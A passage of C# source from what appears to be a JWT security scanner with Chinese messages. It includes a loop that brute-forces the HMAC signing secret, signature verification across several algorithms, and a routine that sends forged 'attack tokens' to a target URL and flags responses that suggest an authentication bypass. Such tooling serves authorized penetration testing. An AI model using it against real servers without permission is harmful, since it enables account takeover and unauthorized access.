            if (TryMatchSecret(token, line, secretMode, out var matchedMode)) return FormatSecret(line, matchedMode);
            if (++tested % 50000 == 0) context.Log($"已测试 {tested} 个密钥", "info");
            if (tested >= 500000) break;
        }

        return null;
    }

    private static (bool Valid, string Message) Verify(ParsedToken token, string keyFile, string jwksFile)
    {
        if (token.Signature.Length == 0) return (false, "Token 没有签名，无法验证");
        var algorithm = token.Algorithm.ToUpperInvariant();
        var data = Encoding.ASCII.GetBytes(token.SigningInput);

        if (algorithm.StartsWith("HS", StringComparison.Ordinal))
        {
            if (!TryHashName(algorithm, out _)) return (false, $"不支持的算法：{algorithm}");
            var secret = keyFile.Length > 0 ? ReadKeyMaterial(keyFile) : "";
            var candidate = Sign(algorithm, token.SigningInput, Encoding.UTF8.GetBytes(secret));
            return candidate.SequenceEqual(token.Signature)
                ? (true, "HMAC 签名校验通过")
                : (false, "HMAC 签名不匹配（密钥可能错误）");
        }

        if (algorithm.StartsWith("RS", StringComparison.Ordinal) || algorithm.StartsWith("PS", StringComparison.Ordinal))
        {
            var material = jwksFile.Length > 0 ? ReadJwksKey(jwksFile) : ReadKeyMaterial(keyFile);
            if (material is null || material.Length == 0) return (false, "未提供可用的 RSA 公钥或 JWKS");
            using var rsa = RSA.Create();
            try
            {
                rsa.ImportFromPem(material);
            }
            catch
            {
                return (false, "RSA 公钥格式无效");
            }
            var hash = HashName(algorithm);
            var padding = algorithm.StartsWith("PS", StringComparison.Ordinal)
                ? RSASignaturePadding.Pss
                : RSASignaturePadding.Pkcs1;
            return rsa.VerifyData(data, token.Signature, hash, padding)
                ? (true, "RSA 签名校验通过")
                : (false, "RSA 签名不匹配");
        }

        if (algorithm.StartsWith("ES", StringComparison.Ordinal))
        {
            var material = ReadKeyMaterial(keyFile);
            if (material.Length == 0) return (false, "未提供 ECDSA 公钥");
            using var ecdsa = ECDsa.Create();
            try
            {
                ecdsa.ImportFromPem(material);
            }
            catch
            {
                return (false, "ECDSA 公钥格式无效");
            }
            return ecdsa.VerifyData(data, token.Signature, HashName(algorithm))
                ? (true, "ECDSA 签名校验通过")
                : (false, "ECDSA 签名不匹配");
        }

        return (false, $"不支持的算法：{algorithm}");
    }

    private static async Task<int> SendAllAsync(string url, string original,
        List<(string Name, string Token, string Note)> tokens, NativeScanRequest request, int timeout,
        NativeScanResult result, CancellationToken cancellationToken)
    {
        var location = request.Option("send-in", "header");
        var headerName = request.Option("header-name", "Authorization").Trim();
        var prefix = request.Option("header-prefix", "Bearer ");
        var cookieName = request.Option("cookie-name", "jwt").Trim();
        var extraCookie = request.Option("cookie", "").Trim();
        var canary = request.Option("canary", "").Trim();
        var delay = request.OptionInt("delay", 0, 0, 5000);
        if (headerName.Length == 0) headerName = "Authorization";
        if (cookieName.Length == 0) cookieName = "jwt";

        var baseline = await SendOneAsync(url, original, location, headerName, prefix, cookieName, extraCookie,
            timeout, cancellationToken).ConfigureAwait(false);
        result.Records.Add(new NativeScanRecord
        {
            Title = "基线请求（原始 Token）",
            Value = $"HTTP {baseline.Status} · {baseline.Length} 字节",
            Status = "info",
            Detail = "用于对比各攻击 Token 的响应差异",
            Data =
            {
                ["category"] = "在线验证",
                ["status"] = baseline.Status.ToString(),
                ["length"] = baseline.Length.ToString(),
            },
        });

        var sent = 0;
        foreach (var (name, value, note) in tokens)
        {
            cancellationToken.ThrowIfCancellationRequested();
            if (delay > 0) await Task.Delay(delay, cancellationToken).ConfigureAwait(false);
            (int Status, long Length, string Body) response;
            try
            {
                response = await SendOneAsync(url, value, location, headerName, prefix, cookieName, extraCookie,
                    timeout, cancellationToken).ConfigureAwait(false);
            }
            catch (OperationCanceledException) when (cancellationToken.IsCancellationRequested) { throw; }
            catch (Exception exception)
            {
                result.Records.Add(new NativeScanRecord
                {
                    Title = $"在线验证 · {name}",
                    Value = exception.Message,
                    Status = "info",
                    Detail = "请求失败",
                    Data = { ["category"] = "在线验证", ["item"] = name },
                });
                continue;
            }

            sent++;
            var hit = canary.Length > 0 && response.Body.Contains(canary, StringComparison.Ordinal);
            var success = response.Status is >= 200 and < 300;
            result.Records.Add(new NativeScanRecord
            {
                Title = $"在线验证 · {name}",
                Value = $"HTTP {response.Status} · {response.Length} 字节",
                Status = hit ? "success" : success && response.Status != baseline.Status ? "warning" : "info",
                Detail = hit ? $"响应命中关键词「{canary}」，疑似绕过" : success
                    ? $"原始 Token HTTP {baseline.Status}，当前 HTTP {response.Status}"
                    : note,
                Data =
                {
                    ["category"] = "在线验证",
                    ["item"] = name,
                    ["status"] = response.Status.ToString(),
                    ["length"] = response.Length.ToString(),
                    ["canary"] = hit ? "命中" : "未命中",
                },
            });
        }

        return sent;
    }

    private static async Task<(int Status, long Length, string Body)> SendOneAsync(string url, string token,
        string location, string headerName, string prefix, string cookieName, string extraCookie, int timeout,
        CancellationToken cancellationToken)
    {
        var headers = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
        if (string.Equals(location, "cookie", StringComparison.OrdinalIgnoreCase))
            headers["Cookie"] = $"{(extraCookie.Length > 0 ? extraCookie + "; " : "")}{cookieName}={token}";
        else
            headers[headerName] = prefix + token;

        var response = await NativeHttp.GetAsync(url, headers, false, timeout, cancellationToken).ConfigureAwait(false);
        var body = response.Length > 512 * 1024 ? response.Text[..(512 * 1024)] : response.Text;
        return (response.StatusCode, response.Length, body);
    }

    private static (string Key, JsonNode? Value)? ParseClaim(string claim)
    {
        if (claim.Length == 0) return null;
        var index = claim.IndexOf('=');
        if (index <= 0) return null;
        var name = claim[..index].Trim();
        var value = claim[(index + 1)..].Trim();
        if (name.Length == 0) return null;
        JsonNode? node = value switch
        {
            "true" => JsonValue.Create(true),
            "false" => JsonValue.Create(false),
            "null" => null,
            _ => long.TryParse(value, out var number) ? JsonValue.Create(number) : JsonValue.Create(value),
        };
        return (name, node);
    }

    private static string ReadKeyMaterial(string pathOrPem)
    {
        if (pathOrPem.Contains("BEGIN", StringComparison.Ordinal)) return pathOrPem;
        var path = ResolvePath(pathOrPem);
        return File.Exists(path) ? File.ReadAllText(path) : "";
    }

    private static string? ReadJwksKey(string jwksFile)
    {
        var path = ResolvePath(jwksFile);
        if (!File.Exists(path)) return null;
        try
        {
            var node = JsonNode.Parse(File.ReadAllText(path));
            if (node?["keys"] is not JsonArray keys) return null;
            foreach (var key in keys)
            {
                if (key is not JsonObject jwk || Text(jwk["kty"]) != "RSA") continue;
                var modulus = Base64UrlDecode(Text(jwk["n"]));
                var exponent = Base64UrlDecode(Text(jwk["e"]));
                if (modulus.Length == 0 || exponent.Length == 0) continue;
                using var rsa = RSA.Create();
                rsa.ImportParameters(new RSAParameters { Modulus = modulus, Exponent = exponent });
                return rsa.ExportSubjectPublicKeyInfoPem();
            }
        }
        catch
        {
            return null;
        }

        return null;
    }

    private static string ResolvePath(string path)
    {
        path = path.Trim().Trim('"');
        return Path.IsPathRooted(path) ? path : Path.Combine(AppContext.BaseDirectory, path);
    }

    private static byte[] Sign(string algorithm, string signingInput, byte[] key)
    {
        var data = Encoding.ASCII.GetBytes(signingInput);
        return algorithm.ToUpperInvariant() switch
        {
            "HS256" => HMACSHA256.HashData(key, data),
            "HS384" => HMACSHA384.HashData(key, data),
            "HS512" => HMACSHA512.HashData(key, data),
            _ => [],
        };
    }

    private static bool TryHashName(string algorithm, out HashAlgorithmName name)
    {
        name = algorithm.ToUpperInvariant() switch
        {
            "HS256" or "RS256" or "ES256" or "PS256" => HashAlgorithmName.SHA256,
            "HS384" or "RS384" or "ES384" or "PS384" => HashAlgorithmName.SHA384,
            "HS512" or "RS512" or "ES512" or "PS512" => HashAlgorithmName.SHA512,
            _ => default,
        };
        return name != default;
    }

    private static HashAlgorithmName HashName(string algorithm)
    {
        TryHashName(algorithm, out var name);
        return name;
    }

    private static string EncodeJson(JsonObject value) => Base64UrlEncode(Encoding.UTF8.GetBytes(value.ToJsonString()));

    private static string Base64UrlEncode(byte[] data) =>
        Convert.ToBase64String(data).TrimEnd('=').Replace('+', '-').Replace('/', '_');

    private static byte[] Base64UrlDecode(string value)
    {
        var text = value.Replace('-', '+').Replace('_', '/');
        text += (text.Length % 4) switch { 2 => "==", 3 => "=", _ => "" };
        return Convert.FromBase64String(text);
    }

    private static string Text(JsonNode? node) =>
        node is JsonValue value && value.TryGetValue<string>(out var text) ? text : "";

    private static long? Number(JsonNode? node)
    {
        if (node is not JsonValue value) return null;
        if (value.TryGetValue<long>(out var number)) return number;
        if (value.TryGetValue<double>(out var real)) return (long)real;
        return null;
    }
}
